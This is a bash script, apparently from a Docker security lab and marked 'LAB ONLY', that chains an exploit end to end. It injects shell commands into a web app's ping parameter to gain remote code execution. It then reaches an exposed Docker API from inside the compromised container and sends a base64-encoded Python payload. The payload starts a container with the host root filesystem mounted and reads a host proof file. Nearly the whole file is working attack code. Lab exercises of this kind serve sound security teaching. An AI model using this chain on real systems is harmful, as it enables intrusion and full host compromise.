#!/usr/bin/env bash
# =============================================================================
#  PRIMARY SINGLE CHAIN — everything below is driven THROUGH the web RCE, so the
#  escape privilege is genuinely obtained from the initial compromise (no
#  operator docker exec). web RCE -> prove the Docker API is reachable from the
#  compromised container -> escape via that API -> read the host marker.
#       bash chain-via-rce.sh [web_url] [api_host] [api_port]
#  defaults: http://localhost:8080  api-exposed  2375    LAB ONLY.
# =============================================================================
set -uo pipefail
URL="${1:-http://localhost:8080}"; AH="${2:-api-exposed}"; AP="${3:-2375}"
MARKER="DOCKER-SEC-LAB host proof"; RESULT="INCONCLUSIVE"
run(){ curl -s --get "$URL/ping" --data-urlencode "host=127.0.0.1; $1" | sed -e 's/<[^>]*>//g'; }
msg(){ printf '\n\033[1;35m[chain]\033[0m %s\n' "$*"; }

msg "0. Confirm RCE in web"
run "id" | grep -q 'uid=' && echo "  RCE ok (runs as: $(run id | tr -d "\n"))" || { echo "  no RCE at $URL"; echo "RESULT: ERROR"; exit 1; }

msg "1. From the compromised container, is the Docker API reachable? ($AH:$AP)"
reach=$(run "python3 -c \"import socket;s=socket.create_connection(('$AH',$AP),3);print('API_REACHABLE')\" 2>&1")
echo "  $reach"
printf '%s' "$reach" | grep -q API_REACHABLE || { echo "  API not reachable from web — primary path C unavailable."; echo "RESULT: NOT_APPLICABLE"; exit 2; }

msg "2. Escape via the API, entirely from inside web (host mounted read-only)"
# Build the escape in Python, ship it base64 through the injection (no quoting pain).
PY=$(cat <<PYEOF
import urllib.request as u, json
api="http://$AH:$AP"
spec={"Image":"ubuntu:22.04","Tty":True,
      "Cmd":["/bin/sh","-c","cat /host/root/HOST_PROOF.txt 2>/dev/null"],
      "HostConfig":{"Binds":["/:/host:ro"]}}
d=json.dumps(spec).encode()
cid=json.load(u.urlopen(u.Request(api+"/containers/create",d,{"Content-Type":"application/json"})))["Id"]
u.urlopen(u.Request(api+"/containers/"+cid+"/start",b""))
u.urlopen(u.Request(api+"/containers/"+cid+"/wait",b""))
print(u.urlopen(api+"/containers/"+cid+"/logs?stdout=1&stderr=1").read().decode(errors="replace"))
try:
    u.urlopen(u.Request(api+"/containers/"+cid+"?force=1&v=1",method="DELETE"))
except Exception:
    pass
PYEOF
)
B64=$(printf '%s' "$PY" | base64 | tr -d '\n')
out=$(run "echo $B64 | base64 -d | python3")
echo "---------------- HOST PROOF (via web RCE -> API) ----------------"
echo "$out"
echo "-----------------------------------------------------------------"
if printf '%s' "$out" | grep -q "$MARKER"; then
  RESULT="SUCCESS"; msg "PRIMARY CHAIN $RESULT: host compromised from the web RCE alone."
else
  msg "host marker not seen -> $RESULT"
fi
echo "RESULT: $RESULT"
